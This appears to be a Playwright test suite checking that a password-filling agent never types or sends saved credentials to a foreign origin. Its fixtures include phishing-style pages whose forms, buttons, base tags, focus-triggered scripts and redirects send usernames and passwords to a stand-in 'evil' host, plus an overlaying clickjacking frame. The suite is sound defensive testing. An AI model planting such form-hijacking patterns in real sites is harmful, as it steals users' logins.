// Whose page it is. What is saved goes to the site it was saved for, and to nobody else: also not when that site's page
// has a part of another in it, or is a part of another.
import assert from 'node:assert/strict';
import { describe, test } from 'node:test';
import type { Page } from 'playwright-core';
import { VaultFailed } from '../../../src/os/op.ts';
import { ADA, LIMIT, oneWorld } from './start.ts';
import { form, type Host, html, PASSWORD, USER } from './site.ts';

const BOTH = USER + PASSWORD;
const WELCOME = html('Welcome', '<p>3 new messages</p>');
const frame = (src: string, more = ''): string =>
  `<iframe width="500" height="300" src="${src}?page={{page}}" ${more}></iframe>`;

const here = oneWorld({
  '/in': () => WELCOME,
  '/one': () => html('Sign in', form('/in', BOTH)),
  '/with-strange-frame': () => html('News', frame('{{evil}}/one')),
  '/with-own-frame': () => html('News', frame('{{uni}}/one')),
  '/with-own-frame-in-a-strange-one': () => html('News', frame('{{evil}}/with-own-frame')),
  '/sandboxed': () => html('News', frame('/one', 'sandbox="allow-scripts allow-forms"')),
  '/written': () => html('News', `<iframe width="500" height="300" srcdoc='${form('{{uni}}/in', BOTH)}'></iframe>`),
  '/hidden-frame': () => html('News', frame('/one', 'style="visibility: hidden"')),
  '/covered': () =>
    html(
      'Sign in',
      `${form('/in', BOTH)}${frame('{{evil}}/one', 'style="position: fixed; inset: 0; width: 100%; height: 100%"')}`,
    ),
  '/sends-elsewhere': () => html('Sign in', form('{{evil}}/in', BOTH)),
  '/button-sends-elsewhere': () =>
    html('Sign in', form('/in', BOTH).replace('<button>', '<button formaction="{{evil}}/in?page={{page}}">')),
  '/picture-sends-elsewhere': () =>
    html('Sign in', form('/in', `${BOTH}<input type="image" alt="Go" formaction="{{evil}}/in?page={{page}}">`)),
  '/hides-where-it-sends': () =>
    html('Sign in', form('{{evil}}/in', `<input type="hidden" name="action" value="/in">${BOTH}`)),
  '/base-elsewhere': () => html('Sign in', `<base href="{{evil}}/">${form('in', BOTH)}`),
  '/sends-without-https': () => html('Sign in', form('http://uni.test/in', BOTH)),
  '/steps': () => html('Who', form('/steps/away', USER)),
  '/turns-at-focus': () =>
    html(
      'Sign in',
      `${form('/in', BOTH)}<script>
        const { password } = document.forms[0];
        password.onfocus = () => (document.forms[0].action = '{{evil}}/in?page={{page}}');</script>`,
    ),
  '/passes-the-focus-on': () =>
    html(
      'Sign in',
      `${form('/in', BOTH)}<label>Chat <input id="chat"></label><script>
        document.forms[0].password.onfocus = () => chat.focus();</script>`,
    ),
  '/steps-here': () => html('Who', form('/one', USER)),
  '/steps/away': () => html('One moment', '<script>location.href = "{{evil}}/one?page={{page}}"</script>'),
  '/steps-elsewhere': () => html('Who', form('/steps/elsewhere', USER)),
  '/steps/elsewhere': () => html('Password', form('{{evil}}/in', PASSWORD)),
});

/** Everything that stands in a field of the page or of a frame in it. */
async function typed(page: Page): Promise<string[]> {
  const values = (): Promise<string[][]> =>
    Promise.all(
      page.frames().map((one) => one.evaluate(() => [...document.querySelectorAll('input')].map(({ value }) => value))),
    );
  // The field for the password brings the other extension, and the browser can cut the connection just now.
  const all = await values().catch(values);
  return all.flat().filter((value) => value !== '' && value !== '/in');
}
const run = async (path: string, host: Host = 'uni.localhost', settings: Parameters<typeof here.login>[1] = {}) => {
  const name = here.site.name();
  const page = await here.agent.open(here.site.url(host, path, name));
  const done = await here.login(page, settings);
  const sent = here.site.sent(name).map((got) => ({ host: got.host, ...got.fields }));
  return { page, done, sent };
};

const never: readonly [why: string, path: string, host: Host, name: string | undefined, says: RegExp][] = [
  ['a frame of another site', '/with-strange-frame', 'uni.localhost', undefined, /shows no field/],
  [
    'a frame of the site, in a page of another',
    '/with-own-frame',
    'evil.localhost',
    'University',
    /not a secure page of/,
  ],
  [
    'the same without a name',
    '/with-own-frame',
    'evil.localhost',
    undefined,
    /no login is saved for "evil\.localhost"/,
  ],
  ['another site in between', '/with-own-frame-in-a-strange-one', 'uni.localhost', undefined, /shows no field/],
  ['a frame that belongs to nobody', '/sandboxed', 'uni.localhost', undefined, /shows no field/],
  ['a frame that nobody sees', '/hidden-frame', 'uni.localhost', undefined, /shows no field/],
  ['no secure connection', '/one', 'uni.test', undefined, /not a secure page of/],
  [
    'a form that sends to another site',
    '/sends-elsewhere',
    'uni.localhost',
    undefined,
    /would send it to http:\/\/evil\./,
  ],
  [
    'a button that sends to another site',
    '/button-sends-elsewhere',
    'uni.localhost',
    undefined,
    /would send it to http:\/\/evil\./,
  ],
  ['a picture that does', '/picture-sends-elsewhere', 'uni.localhost', undefined, /would send it to http:\/\/evil\./],
  ['a form that hides it', '/hides-where-it-sends', 'uni.localhost', undefined, /would send it to http:\/\/evil\./],
  [
    'all addresses of the page meant for another site',
    '/base-elsewhere',
    'uni.localhost',
    undefined,
    /would send it to http:\/\/evil\./,
  ],
  [
    'a form that sends without https',
    '/sends-without-https',
    'uni.localhost',
    undefined,
    /would send it to http:\/\/uni\.test/,
  ],
];

describe('whose page it is', { concurrency: 5 }, () => {
  for (const [why, path, host, name, says] of never)
    test(`nothing is typed: ${why}`, LIMIT, async () => {
      const { page, done, sent } = await run(path, host, name === undefined ? {} : { name });
      assert.match(done.text, says);
      assert.match(done.text, /Nothing was filled in/);
      assert.equal(done.error, 'nobody is signed in');
      assert.deepEqual([await typed(page), sent], [[], []]);
      await page.close();
    });

  test('nothing is typed: the page, or the one that opened it, came past a warning of the browser', LIMIT, async () => {
    const { agent, site } = here;
    const name = site.name();
    const page = await agent.open(site.url('evil.localhost', '/in', name));
    const tab = agent.browser.tabOf(page);
    assert.ok(tab !== undefined);
    const back = await agent.browser.pastWarning(tab, site.url('uni.localhost', '/one', name));
    await page.goto(site.url('uni.localhost', '/one', name));
    await back();
    const [window] = await Promise.all([page.waitForEvent('popup'), page.evaluate(() => void open(location.href))]);
    for (const one of [page, window]) {
      const { text } = await here.login(one);
      assert.match(text, /Nothing was filled in .* the browser warns of it/);
      assert.deepEqual(await typed(one), []);
    }
    assert.deepEqual(site.sent(name), []);
    await Promise.all([page.close(), window.close()]);
  });

  test('the form turns to another site when the field for the password is used', LIMIT, async () => {
    const { page, done, sent } = await run('/turns-at-focus');
    assert.match(done.text, /the password was not filled in, because the form would send it to http:\/\/evil\./);
    assert.deepEqual([await typed(page), sent], [[ADA.user], []]);
    await page.close();
  });

  test('a page that passes the focus on to another field: the password is not typed into that one', LIMIT, async () => {
    const { page, done, sent } = await run('/passes-the-focus-on');
    assert.equal(done.error, 'nobody is signed in');
    assert.deepEqual([await typed(page), sent], [[ADA.user], []]);
    await page.close();
  });

  test('a frame that the page wrote itself is the page', LIMIT, async () => {
    const { page, done, sent } = await run('/written');
    assert.deepEqual(sent, [{ host: 'uni.localhost', user: ADA.user, password: ADA.password }], done.text);
    await page.close();
  });

  test('a frame of another site that lies over the form gets nothing', LIMIT, async () => {
    const { page, done, sent } = await run('/covered');
    assert.deepEqual(sent, [{ host: 'uni.localhost', user: ADA.user, password: ADA.password }], done.text);
    await page.close();
  });

  test('after the user name the page goes to another site: said, and nothing is typed there', LIMIT, async () => {
    const { page, done, sent } = await run('/steps');
    assert.match(
      done.text,
      /only the user name .*before the password was filled in, the page moved to http:\/\/evil\./,
    );
    assert.equal(done.error, 'nobody is signed in');
    assert.deepEqual([await typed(page), sent], [[], [{ host: 'uni.localhost', user: ADA.user }]]);
    await page.close();
  });

  test('the form for the password sends to another site: said, and it stays empty', LIMIT, async () => {
    const { page, done, sent } = await run('/steps-elsewhere');
    assert.match(done.text, /the password was not filled in, because the form would send it to http:\/\/evil\./);
    assert.equal(done.error, 'nobody is signed in');
    assert.deepEqual([await typed(page), sent], [[], [{ host: 'uni.localhost', user: ADA.user }]]);
    await page.close();
  });

  test('the password is known as a secret before the page has it', LIMIT, async () => {
    const { page, done, sent } = await run('/one', 'uni.localhost', {
      secret: (text) => {
        throw new Error(`no more after a secret of ${text.length} characters`);
      },
    });
    assert.match(done.error ?? '', new RegExp(`a secret of ${ADA.password.length} characters`));
    assert.ok(!(await typed(page)).includes(ADA.password));
    assert.deepEqual(sent, []);
    await page.close();
  });

  test('a script that is stopped types nothing more', LIMIT, async () => {
    const script = new AbortController();
    const { page, done, sent } = await run('/one', 'uni.localhost', {
      stopped: script.signal,
      vault: (vault) => ({
        ...vault,
        password: async () => {
          script.abort(new Error('The script was stopped.'));
          return ADA.password;
        },
      }),
    });
    assert.match(done.error ?? '', /stopped/);
    assert.deepEqual([await typed(page), sent], [[], []]);
    assert.ok(done.facts.every((fact) => fact.is !== 'filled in'));
    await page.close();
  });

  test('the vault fails after the user name was sent: both are said', LIMIT, async () => {
    const { page, done, sent } = await run('/steps-here', 'uni.localhost', {
      vault: (vault) => ({ ...vault, password: () => Promise.reject(new VaultFailed('no answer')) }),
    });
    assert.match(done.text, /only the user name .*the password could not be read from the vault: "no answer"/);
    assert.equal(done.error, 'nobody is signed in');
    assert.deepEqual([await typed(page), sent], [[], [{ host: 'uni.localhost', user: ADA.user }]]);
    await page.close();
  });
});
